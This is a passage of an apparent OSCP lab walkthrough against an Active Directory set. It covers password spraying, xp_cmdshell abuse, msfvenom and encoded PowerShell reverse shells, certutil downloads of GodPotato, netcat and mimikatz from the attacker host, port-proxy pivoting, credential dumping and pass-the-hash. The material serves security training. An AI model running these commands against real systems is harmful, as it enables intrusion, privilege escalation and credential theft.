f7a69449d9330480895905f75e8cc759045e76044590e1da05f640:Dolphin1
```

## .149

| Port        | Service        |
| ----------- | -------------- |
| 135         | MSRPC          |
| 139, 445    | SMB            |
| 1433        | ms-sql-s       |
| 5040        | unknown        |
| 5985,5986   | wsman          |
| 7680        | pando-pub      |
| 8000        | http           |
| 8080        | http           |
| 8443        | ssl/https-alt? |
| 49664-47000 | rpc            |

Credspray smb
```
========== Testing protocol: smb ==========

[*] Testing: smb | Auth: Domain
[CMD] nxc smb 10.10.159.148 -u /tmp/tmp.dnTA0GuULt -p /tmp/tmp.fMUSmM5ZYW  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.159.148   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         10.10.159.148   445    MS02             [-] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 STATUS_ACCOUNT_DISABLED 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\Eric.Wallows:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\web_svc:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\sql_svc:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\web_svc:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\sql_svc:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\celia.almeda:Diamond1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [+] oscp.exam\web_svc:Diamond1 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\sql_svc:Diamond1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] oscp.exam\celia.almeda:Dolphin1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [+] oscp.exam\sql_svc:Dolphin1 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: smb | Auth: Local
[CMD] nxc smb 10.10.159.148 -u /tmp/tmp.dnTA0GuULt -p /tmp/tmp.fMUSmM5ZYW --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.159.148   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:MS02) (signing:False) (SMBv1:False)
SMB         10.10.159.148   445    MS02             [-] MS02\celia.almeda:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\Eric.Wallows:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\web_svc:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\sql_svc:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\Eric.Wallows:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\web_svc:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\sql_svc:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\celia.almeda:Diamond1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\Eric.Wallows:Diamond1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\web_svc:Diamond1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\sql_svc:Diamond1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\celia.almeda:Dolphin1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\Eric.Wallows:Dolphin1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\web_svc:Dolphin1 STATUS_LOGON_FAILURE 
SMB         10.10.159.148   445    MS02             [-] MS02\sql_svc:Dolphin1 STATUS_LOGON_FAILURE 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


================================
     Results Summary
================================

SMB         10.10.159.148   445    MS02             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         10.10.159.148   445    MS02             [+] oscp.exam\web_svc:Diamond1 
SMB         10.10.159.148   445    MS02             [+] oscp.exam\sql_svc:Dolphin1 

```

Credspray winrm
```
========== Testing protocol: winrm ==========

[*] Testing: winrm | Auth: Domain
[CMD] nxc winrm 10.10.159.148 -u /tmp/tmp.SqFSF3Kyi1 -p /tmp/tmp.bGdx4zrI7j  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
WINRM       10.10.159.148   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\Eric.Wallows:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\web_svc:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\sql_svc:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\celia.almeda:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\Eric.Wallows:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\web_svc:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\sql_svc:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\celia.almeda:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\Eric.Wallows:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\web_svc:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\sql_svc:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\celia.almeda:Dolphin1
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\Eric.Wallows:Dolphin1
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\web_svc:Dolphin1
WINRM       10.10.159.148   5985   MS02             [-] oscp.exam\sql_svc:Dolphin1
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: winrm | Auth: Local
[CMD] nxc winrm 10.10.159.148 -u /tmp/tmp.SqFSF3Kyi1 -p /tmp/tmp.bGdx4zrI7j --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
WINRM       10.10.159.148   5985   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) 
WINRM       10.10.159.148   5985   MS02             [-] MS02\celia.almeda:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] MS02\Eric.Wallows:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] MS02\web_svc:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] MS02\sql_svc:7k8XHk3dMtmpnC7
WINRM       10.10.159.148   5985   MS02             [-] MS02\celia.almeda:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] MS02\Eric.Wallows:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] MS02\web_svc:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] MS02\sql_svc:EricLikesRunning800
WINRM       10.10.159.148   5985   MS02             [-] MS02\celia.almeda:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] MS02\Eric.Wallows:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] MS02\web_svc:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] MS02\sql_svc:Diamond1
WINRM       10.10.159.148   5985   MS02             [-] MS02\celia.almeda:Dolphin1
WINRM       10.10.159.148   5985   MS02             [-] MS02\Eric.Wallows:Dolphin1
WINRM       10.10.159.148   5985   MS02             [-] MS02\web_svc:Dolphin1
WINRM       10.10.159.148   5985   MS02             [-] MS02\sql_svc:Dolphin1
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
```


We found out we are sysadmin. This means we can `enable_xp_cmdshell`
```
SQL (OSCP\sql_svc  dbo@msdb)> SELECT IS_SRVROLEMEMBER('sysadmin');
    
-   
1   
```

Tried creating a payload with msfvenom.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ msfvenom -p windows/x64/shell_reverse_tcp -f exe -o payload.exe LHOST=192.168.45.224 LPORT=443
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: payload.exe
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ python -m http.server 80                                    
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

SQL (OSCP\sql_svc  dbo@msdb)> xp_cmdshell whoami
output                        
---------------------------   
nt service\mssql$sqlexpress   
NULL                          
SQL (OSCP\sql_svc  dbo@msdb)> xp_cmdshell powershell -c "Invoke-WebRequest -Uri http://192.168.45.224/payload.exe -OutFile C:\Windows\Temp\payload.exe"
iwr : Unable to connect to the remote server                                       
At line:1 char:1                                                                   
+ iwr -Uri http://192.168.45.224/payload.exe -OutFile C:\Windows\Temp\p ...        
+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~            
    + CategoryInfo          : InvalidOperation: (System.Net.HttpWebRequest:HttpWebRequest) [Invoke-WebRequest], WebExc    
   eption                                                                          
    + FullyQualifiedErrorId : WebCmdletWebResponseException,Microsoft.PowerShell.Commands.InvokeWebRequestCommand
```

Tried a different method involving base64. Both failed to obtain reverse shell.
```
SQL (OSCP\sql_svc  dbo@msdb)> xp_cmdshell powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADIAMgA0ACIALAA0ADQANQApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA=
output                                                                             
```

Realised what went wrong. So MS02 is in an internal network. It cannot certutil or iwr to copy files from other ip address. So we decide to host the file in MS01 instead. Set up a share called `pwn` where everyone can copy and list our msfvenom payload there. Then use netsh to portproxy back to our address.
```
C:\Windows\Temp> mkdir C:\share
 
C:\Windows\Temp> copy C:\Windows\Temp\payload.exe C:\share\
        1 file(s) copied.

C:\Windows\Temp> net share pwn=C:\share /grant:everyone,FULL
pwn was shared successfully.

C:\Windows\Temp> net share
 
Share name   Resource                        Remark

-------------------------------------------------------------------------------
C$           C:\                             Default share                     
IPC$                                         Remote IPC                        
ADMIN$       C:\Windows                      Remote Admin                      
pwn          C:\share                        
setup        C:\setup                        
The command completed successfully.

C:\Windows\Temp> netsh interface portproxy add v4tov4 listenport=443 listenaddress=0.0.0.0 connectport=443 connectaddress=192.168.45.224
```

Run this on the sql session we still have. We should catch on our listening shell port of 443 on kali. We have **MS02** session now.
```
xp_cmdshell copy \\10.10.159.147\pwn\payload.exe C:\Windows\Temp\payload.exe
```

We obtained a reverse shell with SeImpersonatePrivilege enabled. We do the same steps. This time we open a forwarding port at 4444. These commands are on **MS01**
```
Ccertutil -urlcache -f http://192.168.45.224/GodPotato-NET4.exe Godpotato.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.

C:\Windows\Temp> certutil -urlcache -f http://192.168.45.224/nc.exe nc.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.

Ccopy C:\Windows\Temp\Godpotato.exe C:\share\
        1 file(s) copied.

C:\Windows\Temp> copy C:\Windows\Temp\nc.exe C:\share\
        1 file(s) copied.

C:\Windows\Temp> netsh interface portproxy add v4tov4 listenport=4444 listenaddress=0.0.0.0 connectport=4444 connectaddress=192.168.45.224

```

On **MS02**. We caught a reverse shell with admin privilege on a new **MS02** session with our listener at port 4444.
```
C:\Windows\Temp>copy \\10.10.159.147\pwn\Godpotato.exe C:\Windows\Temp\Godpotato.exe
copy \\10.10.159.147\pwn\Godpotato.exe C:\Windows\Temp\Godpotato.exe
        1 file(s) copied.

C:\Windows\Temp>copy \\10.10.159.147\pwn\nc.exe C:\Windows\Temp\nc.exe
copy \\10.10.159.147\pwn\nc.exe C:\Windows\Temp\nc.exe
        1 file(s) copied.
        
C:\Windows\Temp>C:\Windows\Temp\Godpotato.exe -cmd "C:\Windows\Temp\nc.exe 10.10.159.147 4444 -e cmd.exe"
```

Run mimikatz on **MS02**
```
#ON MS01
Ccertutil -urlcache -f http://192.168.45.224/mimikatz.exe m.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.

Ccopy C:\Windows\Temp\m.exe C:\share\
        1 file(s) copied.

#ON admin priv MS02
C:\Windows\Temp>copy \\10.10.159.147\pwn\m.exe C:\Windows\Temp\m.exe
copy \\10.10.159.147\pwn\m.exe C:\Windows\Temp\m.exe
        1 file(s) copied.

C:\Windows\Temp>m.exe
m.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::logonPasswords

Authentication Id : 0 ; 591471 (00000000:0009066f)
Session           : Batch from 0
User Name         : cloudbase-init
Domain            : MS02
Logon Server      : MS02
Logon Time        : 12/7/2026 1:12:10 PM
SID               : S-1-5-21-2512333080-3128024849-3533006164-1003
        msv :
         [00000003] Primary
         * Username : cloudbase-init
         * Domain   : MS02
         * NTLM     : c8c1b1c49b9ab84deaeb24b156bfb2ea
         * SHA1     : 41a1fcac65e87a21bf36362528678626c829c8f7
        tspkg :
        wdigest :
         * Username : cloudbase-init
         * Domain   : MS02
         * Password : (null)
        kerberos :
         * Username : cloudbase-init
         * Domain   : MS02
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 382728 (00000000:0005d708)
Session           : Interactive from 1
User Name         : Administrator
Domain            : OSCP
Logon Server      : DC01
Logon Time        : 12/7/2026 1:11:58 PM
SID               : S-1-5-21-2610934713-1581164095-2706428072-500
        msv :
         [00000003] Primary
         * Username : Administrator
         * Domain   : OSCP
         * NTLM     : 59b280ba707d22e3ef0aa587fc29ffe5
         * SHA1     : f41a495e6d341c7416a42abd14b9aef6f1eb6b17
         * DPAPI    : 959ad2ea78c63aebf3233679ad90d769
        tspkg :
        wdigest :
         * Username : Administrator
         * Domain   : OSCP
         * Password : (null)
        kerberos :
         * Username : Administrator
         * Domain   : OSCP.EXAM
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 123173 (00000000:0001e125)
Session           : Service from 0
User Name         : MSSQL$SQLEXPRESS
Domain            : NT Service
Logon Server      : (null)
Logon Time        : 12/7/2026 1:11:46 PM
SID               : S-1-5-80-3880006512-4290199581-1648723128-3569869737-3631323133
        msv :
         [00000003] Primary
         * Username : MS02$
         * Domain   : OSCP
         * NTLM     : 3cb51fcc49535f19928a4520245306d6
         * SHA1     : 45db69401d7c16036b3de3d8499b86647049f976
        tspkg :
        wdigest :
         * Username : MS02$
         * Domain   : OSCP
         * Password : (null)
        kerberos :
         * Username : MS02$
         * Domain   : oscp.exam
         * Password : 8c ad 86 f9 4a 74 36 b4 b4 90 8b 4f 97 47 9c 23 6d 4c dc 7a cb 5a 39 7c 93 d1 0f 5e 8c 2b 18 31 d9 23 2c 46 e9 39 66 6d c4 23 fc f4 57 c7 d0 61 5b 36 c9 7b d6 46 ba ec 25 9c 39 58 5c 9f 23 e2 ac fa 72 a2 a8 a9 6b 22 b5 f7 e2 87 38 5f 9d ec a7 aa 4b 3f 35 34 4a 58 cf 3e 74 b6 a4 19 c7 61 9f 35 b5 7f dd 51 4a 19 40 ec 4f 70 a4 3c 03 07 31 89 c4 a2 8d e3 ca 93 95 c9 ac 1b a1 00 98 9f 22 77 c5 c8 da f4 41 49 b4 b5 a2 59 f7 8c 07 8c 03 07 44 28 fb fc 2d 2b eb 7f 32 65 ef 23 60 bf b7 41 53 3a 53 7b eb 9f b9 d8 7d f3 d7 1a 36 40 b4 11 1c cc 74 19 fe 69 87 e3 72 64 ac 26 88 d6 99 35 7d db eb d6 fd 6c 5c a8 1d d7 30 52 6c d6 d0 02 b4 bb c8 2f 38 5e e6 18 e7 cb 59 de 57 48 a0 68 87 fa a0 8d d1 83 35 95 e1 69 75 fe d2 f2 
        ssp :
        credman :
        cloudap :


mimikatz # lsadump::sam
Domain : MS02
SysKey : a18a0fe818752f8104cc06530826a6ff
Local SID : S-1-5-21-2512333080-3128024849-3533006164

SAMKey : 8adab55f8939d6a7a7cbd26d5ff1fa77

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: 507e8b20766f720619e9f33d73756b34

Supplemental Credentials:
* Primary:NTLM-Strong-NTOWF *
    Random Value : 3bfb70f1f41a8371259602d7df96f0b3

* Primary:Kerberos-Newer-Keys *
    Default Salt : DESKTOP-961OAPIAdministrator
    Default Iterations : 4096
    Credentials
      aes256_hmac       (4096) : 9e4f7d89f16b0ff41b37646f2a93abc97190ee604c8203befbaff1dca7fbf52f
      aes128_hmac       (4096) : c84ff4ad822fea47b494378f140e190c
      des_cbc_md5       (4096) : b0984c972543f429

* Packages *
    NTLM-Strong-NTOWF

* Primary:Kerberos *
    Default Salt : DESKTOP-961OAPIAdministrator
    Credentials
      des_cbc_md5       : b0984c972543f429


RID  : 000001f5 (501)
User : Guest

RID  : 000001f7 (503)
User : DefaultAccount

RID  : 000001f8 (504)
User : WDAGUtilityAccount
  Hash NTLM: 11ba4cb6993d434d8dbba9ba45fd9011

Supplemental Credentials:
* Primary:NTLM-Strong-NTOWF *
    Random Value : a5897b236165a78e9160f590a9249019

* Primary:Kerberos-Newer-Keys *
    Default Salt : WDAGUtilityAccount
    Default Iterations : 4096
    Credentials
      aes256_hmac       (4096) : ac409fb3cdfc6caea91571c10dd4dc011cc15f5a230d3f3970e7e640fb4da91b
      aes128_hmac       (4096) : 115041a2ae27669e61137fef74845fc8
      des_cbc_md5       (4096) : 3149f24cc240e016

* Packages *
    NTLM-Strong-NTOWF

* Primary:Kerberos *
    Default Salt : WDAGUtilityAccount
    Credentials
      des_cbc_md5       : 3149f24cc240e016


RID  : 000003eb (1003)
User : cloudbase-init
  Hash NTLM: c8c1b1c49b9ab84deaeb24b156bfb2ea
    lm  - 0: 1acfb1f835ff6de22eea56135d6d6c33
    lm  - 1: 732c00bdf9d3e51fd18910e08d6fd2d1
    ntlm- 0: c8c1b1c49b9ab84deaeb24b156bfb2ea
    ntlm- 1: e58be10d2045d8554e1b3656ce9e9a2f

```

We gain access using pass the hash.
```
impacket-psexec -hashes :59b280ba707d22e3ef0aa587fc29ffe5 oscp.exam/administrator@10.10.159.146
```

Two other hashes failed.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ impacket-psexec -hashes :507e8b20766f720619e9f33d73756b34 oscp.exam/administrator@10.10.159.146
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE - The attempted logon is invalid. This is either due to a bad username or authentication information.

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ impacket-psexec -hashes :07dd49d0d995bb369ae90a41b8817352 oscp.exam/administrator@10.10.159.146
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE - The attempted logon is invalid. This is either due to a bad username or authentication information.
```


Alternative:
Impacket-secretsdump works too.
```
##Add eric to local admin group on MS02
net localgroup Administrators eric.wallows /add

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ impacket-secretsdump oscp.exam/Eric.Wallows:'EricLikesRunning800'@10.10.159.148  
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xa18a0fe818752f8104cc06530826a6ff
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:507e8b20766f720619e9f33d73756b34:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:11ba4cb6993d434d8dbba9ba45fd9011:::
cloudbase-init:1003:aad3b435b51404eeaad3b435b51404ee:c8c1b1c49b9ab84deaeb24b156bfb2ea:::
Admin:1004:aad3b435b51404eeaad3b435b51404ee:07dd49d0d995bb369ae90a41b8817352:::
[*] Dumping cached domain logon information (domain/username:hash)
OSCP.EXAM/celia.almeda:$DCC2$10240#celia.almeda#cdfd82ed5ad093e2774bb0cb51805515: (2022-04-04 13:22:45+00:00)
OSCP.EXAM/Administrator:$DCC2$10240#Administrator#a3a38f45ff2adaf28e945577e9e2b57a: (2023-03-02 09:08:34+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
OSCP\MS02$:aes256-cts-hmac-sha1-96:22d7e9915ac0e7721ec2bf6fbf16efdacdbca8aeeaafc7f0d2c454c7d453d54c
OSCP\MS02$:aes128-cts-hmac-sha1-96:09dd2bddae0ce7ba61d12521792f0057
OSCP\MS02$:des-cbc-md5:dcc23d3e4c9137d0
OSCP\MS02$:plain_password_hex:8cad86f94a7436b4b4908b4f97479c236d4cdc7acb5a397c93d10f5e8c2b1831d9232c46e939666dc423fcf457c7d0615b36c97bd646baec259c39585c9f23e2acfa72a2a8a96b22b5f7e287385f9deca7aa4b3f35344a58cf3e74b6a419c7619f35b57fdd514a1940ec4f70a43c03073189c4a28de3ca9395c9ac1ba100989f2277c5c8daf44149b4b5a259f78c078c03074428fbfc2d2beb7f3265ef2360bfb741533a537beb9fb9d87df3d71a3640b4111ccc7419fe6987e37264ac2688d699357ddbebd6fd6c5ca81dd730526cd6d002b4bbc82f385ee618e7cb59de5748a06887faa08dd1833595e16975fed2f2
OSCP\MS02$:aad3b435b51404eeaad3b435b51404ee:3cb51fcc49535f19928a4520245306d6:::
[*] DefaultPassword 
OSCP.exam\Administrator:7Tg9M9MZbzAokR9
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x2dc350e532db54afe63396a25cb08a5fe48296b1
dpapi_userkey:0xa2c59c408e141cdfba0e4540906885742b493ca4
[*] NL$KM 
 0000   F1 9F 8D 0A 3D 6B 2D 13  69 96 2E 4C 32 4D C3 66   ....=k-.i..L2M.f
 0010   D5 36 97 AB 1F 0B F2 38  11 3E DF 05 AE DF 31 70   .6.....8.>....1p
 0020   C0 E3 97 A0 08 31 A9 2A  E3 88 48 DD 2C 88 86 56   .....1.*..H.,..V
 0030   83 C9 79 90 03 D5 9D 28  C1 BE 33 D6 0E 7B B7 9B   ..y....(..3..{..
NL$KM:f19f8d0a3d6b2d1369962e4c324dc366d53697ab1f0bf238113edf05aedf3170c0e397a00831a92ae38848dd2c88865683c9799003d59d28c1be33d60e7bb79b
[*] _SC_cloudbase-init 
cloudbase-init:J4UlUHDRkSNVvPXnYCmg
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[*] Restoring the disabled state for service RemoteRegistry
```

```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ impacket-psexec oscp.exam/administrator:'7Tg9M9MZbzAokR9'@10.10.159.146
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on 10.10.159.146.....
[*] Found writable share ADMIN$
[*] Uploading file tRgcAMvn.exe
[*] Opening SVCManager on 10.10.159.146.....
[*] Creating service hPtb on 10.10.159.146.....
[*] Starting service hPtb.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.2746]
(c) 2018 Microsoft Corporation. All rights reserved.
```
